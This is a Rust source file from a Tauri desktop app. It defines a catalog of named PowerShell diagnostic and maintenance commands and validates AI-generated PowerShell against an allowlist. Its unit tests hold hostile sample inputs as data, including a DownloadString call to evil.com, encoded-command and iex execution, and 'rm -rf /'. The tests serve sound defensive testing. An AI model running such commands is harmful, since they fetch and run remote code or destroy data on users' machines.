// src-tauri/src/cmd_catalog.rs
// Named PowerShell Command Catalog (Allowlist for Issue #121 C-1)
//
// This module replaces the denylist-only approach with a command catalog.
// Every predefined PowerShell command in the app is registered here with
// its name, script, category, and audit severity.
//
// The `run_ps` Tauri command is REPLACED by `run_catalog_command` for
// all predefined commands. Raw PS execution is only available through
// `run_ps_safe` for AI-generated diagnostics, which has additional layers:
//   - Attestation gate (must pass environment authentication)
//   - Audit logging of every execution
//   - Command allowlist patterns (denylist as backup)
//   - Rate limiting via the existing rate limiter
//   - Output sanitization and size limiting
//   - Local execution only (no remote)

use serde::{Deserialize, Serialize};

// ─── Command Category ──────────────────────────────────────────

/// Category of a PowerShell command, used for audit severity and gating.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub enum CommandCategory {
    /// Read-only diagnostic queries (safe, no side effects)
    ReadOnly,
    /// Diagnostic commands that may have minor side effects (e.g. ping)
    Diagnostic,
    /// Maintenance operations (e.g. clearing temp files, flushing DNS)
    Maintenance,
    /// Destructive operations (e.g. disabling users, stopping services)
    Destructive,
}

impl CommandCategory {
    #[expect(dead_code)]
    pub fn audit_severity(&self) -> &'static str {
        match self {
            CommandCategory::ReadOnly => "info",
            CommandCategory::Diagnostic => "info",
            CommandCategory::Maintenance => "warning",
            CommandCategory::Destructive => "critical",
        }
    }

    /// Whether commands in this category require attestation authorization.
    pub fn requires_attestation(&self) -> bool {
        matches!(self, CommandCategory::Maintenance | CommandCategory::Destructive)
    }
}

// ─── Registered Command ────────────────────────────────────────

/// A single registered command in the catalog.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CatalogCommand {
    /// Unique command name (snake_case), used as the frontend reference
    pub name: &'static str,
    /// The PowerShell script to execute
    pub script: &'static str,
    /// Human-readable description
    pub description: &'static str,
    /// Category for gating and audit
    pub category: CommandCategory,
    /// Default timeout in seconds
    pub timeout_secs: u64,
    /// Whether this command can run remotely (requires target hostname)
    pub supports_remote: bool,
}

// ═══════════════════════════════════════════════════════════════
//  COMMAND CATALOG
//  Every PowerShell command accessible from the frontend is
//  registered here. When adding a new frontend PS command, add
//  an entry here FIRST.
// ═══════════════════════════════════════════════════════════════

/// The complete catalog of all named PowerShell commands.
pub fn get_catalog() -> Vec<CatalogCommand> {
    vec![
        // ─── Read-Only: System Info ─────────────────────────────
        CatalogCommand {
            name: "get_computer_name",
            script: "$env:COMPUTERNAME",
            description: "Get local computer name",
            category: CommandCategory::ReadOnly,
            timeout_secs: 5,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_dashboard_stats",
            script: include_dashboard_stats(),
            description: "Get dashboard system statistics",
            category: CommandCategory::ReadOnly,
            timeout_secs: 25,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_dashboard_issues",
            script: include_dashboard_issues(),
            description: "Get dashboard issues and alerts",
            category: CommandCategory::ReadOnly,
            timeout_secs: 20,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_processes",
            script: "Get-Process | Select-Object Id,Name,CPU,RamMB,Path",
            description: "Get running processes",
            category: CommandCategory::ReadOnly,
            timeout_secs: 30,
            supports_remote: true,
        },
        CatalogCommand {
            name: "get_services",
            script: "Get-Service | Select-Object Name,DisplayName,Status,StartType | ConvertTo-Json -Compress",
            description: "Get all services",
            category: CommandCategory::ReadOnly,
            timeout_secs: 20,
            supports_remote: true,
        },
        CatalogCommand {
            name: "get_drives",
            script: include_get_drives(),
            description: "Get disk/drive information",
            category: CommandCategory::ReadOnly,
            timeout_secs: 20,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_smart_data",
            script: include_get_smart_data(),
            description: "Get S.M.A.R.T. disk health data",
            category: CommandCategory::ReadOnly,
            timeout_secs: 15,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_network_adapters",
            script: include_get_network_adapters(),
            description: "Get network adapter information",
            category: CommandCategory::ReadOnly,
            timeout_secs: 15,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_events",
            script: include_get_events(),
            description: "Get system/application/security events",
            category: CommandCategory::ReadOnly,
            timeout_secs: 30,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_system_info",
            script: include_get_system_info(),
            description: "Get comprehensive system information",
            category: CommandCategory::ReadOnly,
            timeout_secs: 15,
            supports_remote: false,
        },
        CatalogCommand {
            name: "check_workstation_features",
            script: include_check_workstation_features(),
            description: "Check RDP, PSRemoting, SCCM, domain status",
            category: CommandCategory::ReadOnly,
            timeout_secs: 10,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_installed_software",
            script: include_get_installed_software(),
            description: "Get list of installed software",
            category: CommandCategory::ReadOnly,
            timeout_secs: 30,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_security_logs",
            script: include_get_security_logs(),
            description: "Get security event logs",
            category: CommandCategory::ReadOnly,
            timeout_secs: 30,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_update_history",
            script: include_get_update_history(),
            description: "Get Windows Update history",
            category: CommandCategory::ReadOnly,
            timeout_secs: 20,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_group_policy_results",
            script: "gpresult /r /scope computer",
            description: "Get Group Policy results",
            category: CommandCategory::ReadOnly,
            timeout_secs: 30,
            supports_remote: false,
        },
        CatalogCommand {
            name: "get_app_diag",
            script: include_get_app_diag(),
            description: "Get application diagnostic logs",
            category: CommandCategory::ReadOnly,
            timeout_secs: 25,
            supports_remote: false,
        },

        // ─── Diagnostic (minor side effects) ────────────────────
        CatalogCommand {
            name: "ping_host",
            script: include_ping_host(),
            description: "Ping a host (ICMP + TCP fallback)",
            category: CommandCategory::Diagnostic,
            timeout_secs: 8,
            supports_remote: false,
        },
        CatalogCommand {
            name: "test_port_connectivity",
            script: include_test_port_connectivity(),
            description: "Test TCP port connectivity to a remote host",
            category: CommandCategory::Diagnostic,
            timeout_secs: 10,
            supports_remote: false,
        },

        // ─── Maintenance Operations ─────────────────────────────
        CatalogCommand {
            name: "flush_dns",
            script: "Clear-DnsClientCache; ipconfig /flushdns",
            description: "Clear DNS cache",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "clear_temp_files",
            script: "Remove-Item $env:TEMP\\* -Recurse -Force -ErrorAction SilentlyContinue",
            description: "Clear temporary files",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "clear_recycle_bin",
            script: "Clear-RecycleBin -Force -ErrorAction SilentlyContinue",
            description: "Empty recycle bin",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "clear_prefetch",
            script: "Remove-Item $env:WINDIR\\Prefetch\\* -Force -ErrorAction SilentlyContinue",
            description: "Clear Windows prefetch cache",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "clean_disk",
            script: "cleanmgr /d C: /sageset:65535 | Out-Null; cleanmgr /d C: /sagerun:65535",
            description: "Run Windows disk cleanup",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "renew_ip",
            script: "ipconfig /release; ipconfig /renew",
            description: "Release and renew IP address",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "flush_arp",
            script: "arp -d *",
            description: "Clear ARP cache",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "restart_net_adapter",
            script: "Get-NetAdapter | Where-Object Status -eq 'Up' | Restart-NetAdapter -Confirm:`$false",
            description: "Restart active network adapter",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "reset_winsock",
            script: "netsh winsock reset catalog",
            description: "Reset Winsock catalog",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "reset_tcp_ip",
            script: "netsh int ip reset C:\\TCPReset.log",
            description: "Reset TCP/IP stack",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "run_sfc_scannow",
            script: "sfc /scannow",
            description: "Run System File Checker",
            category: CommandCategory::Maintenance,
            timeout_secs: 600,
            supports_remote: false,
        },
        CatalogCommand {
            name: "run_dism_restore",
            script: "DISM /Online /Cleanup-Image /RestoreHealth",
            description: "Run DISM image restore",
            category: CommandCategory::Maintenance,
            timeout_secs: 1800,
            supports_remote: false,
        },
        CatalogCommand {
            name: "run_chkdsk",
            script: "chkdsk C: /f /r",
            description: "Check disk for errors",
            category: CommandCategory::Maintenance,
            timeout_secs: 600,
            supports_remote: false,
        },
        CatalogCommand {
            name: "repair_wmi",
            script: "winmgmt /salvagerepository",
            description: "Repair WMI repository",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "reset_windows_update",
            script: "net stop wuauserv; net stop bits; Remove-Item $env:WINDIR\\SoftwareDistribution -Recurse -Force -ErrorAction SilentlyContinue; net start wuauserv; net start bits",
            description: "Reset Windows Update components",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "restart_print_spooler",
            script: "Restart-Service Spooler -Force",
            description: "Restart print spooler service",
            category: CommandCategory::Maintenance,
            timeout_secs: 20,
            supports_remote: false,
        },
        CatalogCommand {
            name: "clear_print_jobs",
            script: "Get-PrintJob -PrinterName * | Remove-PrintJob; Restart-Service Spooler -Force",
            description: "Clear stuck print jobs and restart spooler",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "purge_kerberos_tickets",
            script: "klist purge",
            description: "Purge Kerberos tickets",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "reregister_dlls",
            script: "Get-ChildItem $env:WINDIR\\system32\\*.dll -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.Length -gt 0 } | ForEach-Object { regsvr32 /s $_.FullName }",
            description: "Re-register all system DLLs",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "reset_ie_defaults",
            script: "RunDll32.exe InetCpl.cpl,ResetIEtoDefaults",
            description: "Reset Internet Explorer to defaults",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
        CatalogCommand {
            name: "run_gpupdate",
            script: "gpupdate /force",
            description: "Force Group Policy update",
            category: CommandCategory::Maintenance,
            timeout_secs: 60,
            supports_remote: false,
        },
    ]
}

/// Look up a command by name. Returns `None` if not found.
pub fn find_command(name: &str) -> Option<CatalogCommand> {
    get_catalog().into_iter().find(|cmd| cmd.name == name)
}

/// Get all command names (for frontend enumeration).
#[expect(dead_code)]
pub fn get_command_names() -> Vec<&'static str> {
    get_catalog().into_iter().map(|cmd| cmd.name).collect()
}

// ═══════════════════════════════════════════════════════════════
//  ALLOWLIST PATTERNS FOR SAFE PS EXECUTION (AI diagnostics)
//  When AI generates dynamic PowerShell, the script must match
//  at least one of these patterns to be allowed through.
// ═══════════════════════════════════════════════════════════════

/// Patterns that AI-generated diagnostics commands MUST match.
/// These are compiled into regex at runtime by `validate_ai_command`.
pub const AI_COMMAND_ALLOWLIST: &[&str] = &[
    // Read-only system queries
    r#"^\s*(Get|Select|Where|Format|Measure|Compare|Group|Sort)\s"#,
    r#"^\s*\$[A-Za-z]"#,
    // Process/service/disk queries
    r#"^\s*(Get-(Process|Service|Disk|Drive|Volume|Partition|CimInstance|WinEvent|WmiObject|NetAdapter|NetIPAddress|PSDrive|LocalUser|ChildItem|ItemProperty|HotFix|ComputerInfo|WUInstallation))"#,
    r#"^\s*(Get-(Printer|PrintJob|ScheduleTask|ScheduledTask))"#,
    // WMI/CIM queries
    r#"^\s*(Get-CimInstance|Get-WmiObject|gwmi|gcim)"#,
    // Registry reads
    r#"^\s*Get-ItemProperty\s"#,
    // Pipeline output formatting (safe)
    r#"^\s*ConvertTo-(Json|Csv|Html)"#,
    // Select-Object / Where-Object pipelines (read-only)
    r#"^\s*[A-Za-z].*\| (Select-Object|Where-Object|Sort-Object|Group-Object|Measure-Object|ForEach-Object)\s"#,
    // Simple variable assignments with safe patterns
    r#"^\s*\$\w+\s*=\s*(Get-|New-Object\s+System\.(Net|Diagnostics|Collections))"#,
    // Try/catch wrapped diagnostic blocks
    r#"^\s*try\s*\{"#,
    // Ping/test connections (safe)
    r#"^\s*(Test-Connection|Test-NetConnection|Test-WSMan)"#,
    // Output to JSON (safe terminal operation)
    r#"^\s*\|\s*ConvertTo-Json"#,
];

/// Validate that a PowerShell command from the AI module is safe to execute.
/// Returns `Ok(())` if the command matches an allowlist pattern and
/// does NOT contain a denylist pattern.
pub fn validate_ai_command(cmd: &str) -> Result<(), String> {
    let trimmed = cmd.trim();

    // 1. Check denylist (backup — same patterns from ps.rs)
    if let Some(pattern) = crate::ps::find_denylist_match(trimmed) {
        return Err(format!(
            "AI command contains disallowed pattern: '{}'",
            pattern
        ));
    }

    // 2. Check allowlist — at least one pattern must match
    // Match against original case (PowerShell is case-insensitive, but our
    // regex patterns use standard PowerShell casing like "Get-Process").
    for pattern in AI_COMMAND_ALLOWLIST {
        if let Ok(re) = regex_lite::Regex::new(pattern) {
            if re.is_match(trimmed) {
                return Ok(());
            }
        }
    }

    // 3. Also allow pure JSON output of variables (common AI pattern)
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with('$') && lower.contains("convertto-json") {
        return Ok(());
    }

    Err(format!(
        "AI command does not match any safe pattern. \
         Only read-only diagnostics are allowed. Command starts with: {}",
        &trimmed.chars().take(80).collect::<String>()
    ))
}

// ═══════════════════════════════════════════════════════════════
//  INLINE SCRIPT HELPERS
//  These match the scripts from system.rs, extracted for the catalog.
//  The actual system.rs functions call ps::run_ps() directly with
//  their hardcoded scripts — those are safe (backend-originated).
//  These catalog versions mirror them for frontend-originated calls.
// ═══════════════════════════════════════════════════════════════

fn include_dashboard_stats() -> &'static str {
    r#"
$os  = Get-CimInstance Win32_OperatingSystem
$tR  = [math]::Round($os.TotalVisibleMemorySize / 1MB, 1)
$uR  = [math]::Round(($os.TotalVisibleMemorySize - $os.FreePhysicalMemory) / 1MB, 1)
$d   = Get-PSDrive C -ErrorAction SilentlyContinue
$dT  = if ($d) { [math]::Round(($d.Used + $d.Free) / 1GB) } else { 0 }
$dU  = if ($d) { [math]::Round($d.Used / 1GB) } else { 0 }
$up  = (Get-Date) - $os.LastBootUpTime
$cs  = Get-CimInstance Win32_ComputerSystem
$bio = Get-CimInstance Win32_BIOS
$ip  = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -ne '127.0.0.1' -and $_.PrefixOrigin -ne 'WellKnown' } | Select-Object -First 1).IPAddress
$un  = $cs.UserName -replace '.*\\',''
$lu  = Get-LocalUser $un -EA 0
$ll  = if ($lu -and $lu.LastLogon) { $lu.LastLogon.ToString('MMM dd HH:mm') } else { '' }
[PSCustomObject]@{
  totalRAM    = $tR
  usedRAM     = $uR
  diskTotalGB = $dT
  diskUsedGB  = $dU
  uptimeDays  = $up.Days
  uptimeHours = $up.Hours
  lastBoot    = $os.LastBootUpTime.ToString('MMM dd HH:mm')
  osCaption   = ($os.Caption -replace 'Microsoft Windows ','Windows ')
  loggedUser  = $un
  lastLogon   = $ll
  ipAddress   = $ip
  serialNum   = $bio.SerialNumber
  manufacturer = $cs.Manufacturer
  model       = $cs.Model
  biosVer     = $bio.SMBIOSBIOSVersion
  biosDate    = $bio.ReleaseDate.ToString('MMM dd yyyy')
} | ConvertTo-Json -Compress
"#.trim()
}

fn include_dashboard_issues() -> &'static str {
    r#"
$issues = @()
$spooler = Get-Service Spooler -EA 0
if (-not $spooler -or $spooler.Status -ne 'Running') { $issues += [PSCustomObject]@{ type='Print Spooler'; status='Stopped'; severity='warning' } }
$wuauserv = Get-Service wuauserv -EA 0
if (-not $wuauserv -or $wuauserv.Status -ne 'Running') { $issues += [PSCustomObject]@{ type='Windows Update'; status='Stopped'; severity='warning' } }
$ccmexec = Get-Service CcmExec -EA 0
if ($ccmexec -and $ccmexec.Status -ne 'Running') { $issues += [PSCustomObject]@{ type='SCCM Agent'; status='Stopped'; severity='warning' } }
$disk = Get-PSDrive C -EA 0
if ($disk -and ($disk.Used / $disk.Free) -gt 0.9) { $issues += [PSCustomObject]@{ type='Disk Space'; status='Low'; severity='critical' } }
if ($issues.Count -eq 0) { $issues += [PSCustomObject]@{ type='All Systems'; status='Normal'; severity='ok' } }
$issues | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_drives() -> &'static str {
    r#"
Get-PSDrive -PSProvider FileSystem | Select-Object Name,
    @{N='SizeGB';E={[math]::Round(($_.Used + $_.Free) / 1GB, 1)}},
    @{N='UsedGB';E={[math]::Round($_.Used / 1GB, 1)}},
    @{N='FreeGB';E={[math]::Round($_.Free / 1GB, 1)}},
    @{N='FreePct';E={[math]::Round(($_.Free / ($_.Used + $_.Free)) * 100, 1)}},
    Root | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_smart_data() -> &'static str {
    r#"
Get-Disk | Get-StorageReliabilityCounter | Select-Object DeviceId,
    Wear, ReadErrorsTotal, WriteErrorsTotal, ReadLatencyMax,
    WriteLatencyMax, PowerOnHours, Temperature | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_network_adapters() -> &'static str {
    r#"
Get-NetAdapter | Where-Object Status -eq Up | Select-Object Name,
    InterfaceDescription, Status, LinkSpeed,
    @{N='IPAddress';E={(Get-NetIPAddress -InterfaceIndex $_.ifIndex -AddressFamily IPv4 -EA 0).IPAddress -join ', '}},
    MacAddress | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_events() -> &'static str {
    r#"
Get-WinEvent -LogName System -MaxEvents 100 -EA 0 | Select-Object TimeCreated, Id, LevelDisplayName, ProviderName, Message | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_system_info() -> &'static str {
    r#"
$os = Get-CimInstance Win32_OperatingSystem
$cs = Get-CimInstance Win32_ComputerSystem
$bio = Get-CimInstance Win32_BIOS
$proc = Get-CimInstance Win32_Processor
[PSCustomObject]@{
  osName = $os.Caption
  osVersion = $os.Version
  osArch = $os.OSArchitecture
  manufacturer = $cs.Manufacturer
  model = $cs.Model
  serialNum = $bio.SerialNumber
  cpuName = $proc.Name
  cpuCores = $proc.NumberOfCores
  cpuLogical = $proc.NumberOfLogicalProcessors
  totalRamGB = [math]::Round($cs.TotalPhysicalMemory / 1GB, 1)
  biosVersion = $bio.SMBIOSBIOSVersion
  biosDate = $bio.ReleaseDate.ToString('yyyy-MM-dd')
  domain = $cs.Domain
  loggedUser = $cs.UserName
} | ConvertTo-Json -Compress
"#.trim()
}

fn include_check_workstation_features() -> &'static str {
    r#"
$rdp   = try { (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -EA Stop).fDenyTSConnections -eq 0 } catch { $false }
$psrem = try { if ((Get-Service WinRM -EA 0).Status -eq 'Running') { Test-WSMan -ComputerName localhost -EA 0 | Out-Null; $true } else { $false } } catch { $false }
$cs    = Get-CimInstance Win32_ComputerSystem
$ws    = if ($cs.PartOfDomain) { 'domain' } else { 'workgroup' }
$sccm  = (Test-Path "$env:SystemRoot\CCM") -or ((Get-Service CcmExec -EA 0).Status -eq 'Running')
[PSCustomObject]@{ workstation=$ws; rdpEnabled=$rdp; psRemotingEnabled=$psrem; sccmInstalled=$sccm } | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_installed_software() -> &'static str {
    r#"
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*, HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* 2>$null |
Where-Object DisplayName |
Select-Object DisplayName, Publisher, DisplayVersion,
    @{N='InstallDate';E={$_.InstallDate -replace '(\d{4})(\d{2})(\d{2})','$1-$2-$3'}},
    @{N='SizeMB';E={if ($_.EstimatedSize) {[math]::Round($_.EstimatedSize / 1024, 1)} else {0}}} |
Sort-Object DisplayName | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_security_logs() -> &'static str {
    r#"
Get-WinEvent -LogName Security -MaxEvents 200 -EA 0 | Select-Object TimeCreated, Id, LevelDisplayName, Message | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_update_history() -> &'static str {
    r#"
$session = New-Object -ComObject Microsoft.Update.Session
$searcher = $session.CreateUpdateSearcher()
$history = $searcher.QueryHistory(0, 50) | Select-Object Date, Title, ResultCode, HResult, Description
$history | ConvertTo-Json -Compress
"#.trim()
}

fn include_get_app_diag() -> &'static str {
    r#"
Get-WinEvent -LogName Application -MaxEvents 100 -EA 0 | Select-Object TimeCreated, Id, LevelDisplayName, ProviderName, Message | ConvertTo-Json -Compress
"#.trim()
}

fn include_ping_host() -> &'static str {
    r#"
param($hostname)
try {
    $ping = New-Object System.Net.NetworkInformation.Ping
    $result = $ping.Send($hostname, 2000)
    if ($result.Status -eq 'Success') { $result.RoundtripTime }
    else {
        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        $tcp = New-Object System.Net.Sockets.TcpClient
        try {
            $task = $tcp.ConnectAsync($hostname, 445)
            if ($task.Wait(2000)) { [long]$sw.ElapsedMilliseconds } else { -1 }
        } catch { -1 } finally { $tcp.Close() }
    }
} catch { -1 }
"#.trim()
}

fn include_test_port_connectivity() -> &'static str {
    r#"
param($hostname, $port)
try {
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $tcp = New-Object System.Net.Sockets.TcpClient
    $task = $tcp.ConnectAsync($hostname, $port)
    if ($task.Wait(5000)) { [long]$sw.ElapsedMilliseconds } else { -1 }
    $tcp.Close()
} catch { -1 }
"#.trim()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catalog_contains_commands() {
        let catalog = get_catalog();
        assert!(!catalog.is_empty(), "Catalog should have commands");
    }

    #[test]
    fn all_commands_have_unique_names() {
        let catalog = get_catalog();
        let mut names: Vec<&str> = catalog.iter().map(|c| c.name).collect();
        names.sort();
        names.dedup();
        assert_eq!(names.len(), catalog.len(), "All command names must be unique");
    }

    #[test]
    fn find_command_works() {
        let cmd = find_command("flush_dns");
        assert!(cmd.is_some(), "flush_dns should be found");
        assert_eq!(cmd.unwrap().name, "flush_dns");
    }

    #[test]
    fn find_command_nonexistent_returns_none() {
        assert!(find_command("nonexistent_command_xyz").is_none());
    }

    #[test]
    fn ai_allowlist_allows_get_process() {
        assert!(validate_ai_command("Get-Process | Select-Object Id,Name,CPU").is_ok());
    }

    #[test]
    fn ai_allowlist_allows_get_service() {
        assert!(validate_ai_command("Get-Service Spooler -EA 0 | Select-Object Name,Status").is_ok());
    }

    #[test]
    fn ai_allowlist_allows_cim_query() {
        assert!(validate_ai_command("Get-CimInstance Win32_OperatingSystem | Select-Object Caption,Version").is_ok());
    }

    #[test]
    fn ai_allowlist_allows_json_output() {
        assert!(validate_ai_command("$result = Get-Process -Name svchost; $result | Select-Object Id,Name | ConvertTo-Json -Compress").is_ok());
    }

    #[test]
    fn ai_allowlist_blocks_invoke_expression() {
        assert!(validate_ai_command("Invoke-Expression $x").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_download_string() {
        assert!(validate_ai_command("(New-Object Net.WebClient).DownloadString('http://evil.com')").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_encoded_command() {
        assert!(validate_ai_command("powershell -EncodedCommand AABB==").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_iex() {
        assert!(validate_ai_command("iex $cmd").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_start_process() {
        assert!(validate_ai_command("Start-Process powershell -ArgumentList '-NoProfile -Command iex'").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_random_string() {
        assert!(validate_ai_command("rm -rf /").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_stop_computer() {
        assert!(validate_ai_command("Stop-Computer -Force").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_restart_computer() {
        assert!(validate_ai_command("Restart-Computer -Force").is_err());
    }

    #[test]
    fn ai_allowlist_blocks_remove_item() {
        assert!(validate_ai_command("Remove-Item C:\\ -Recurse -Force").is_err());
    }

    #[test]
    fn all_catalog_commands_have_valid_scripts() {
        for cmd in get_catalog() {
            assert!(!cmd.script.is_empty(), "Command '{}' has empty script", cmd.name);
        }
    }

    #[test]
    fn maintenance_commands_require_attestation() {
        for cmd in get_catalog() {
            if cmd.category == CommandCategory::Maintenance || cmd.category == CommandCategory::Destructive {
                assert!(
                    cmd.category.requires_attestation(),
                    "Command '{}' should require attestation",
                    cmd.name
                );
            }
        }
    }

    #[test]
    fn ai_allowlist_allows_try_catch_block() {
        assert!(validate_ai_command(r#"try { $ping = New-Object System.Net.NetworkInformation.Ping; $result = $ping.Send('localhost', 2000); if ($result.Status -eq 'Success') { $result.RoundtripTime } } catch { -1 }"#).is_ok());
    }
}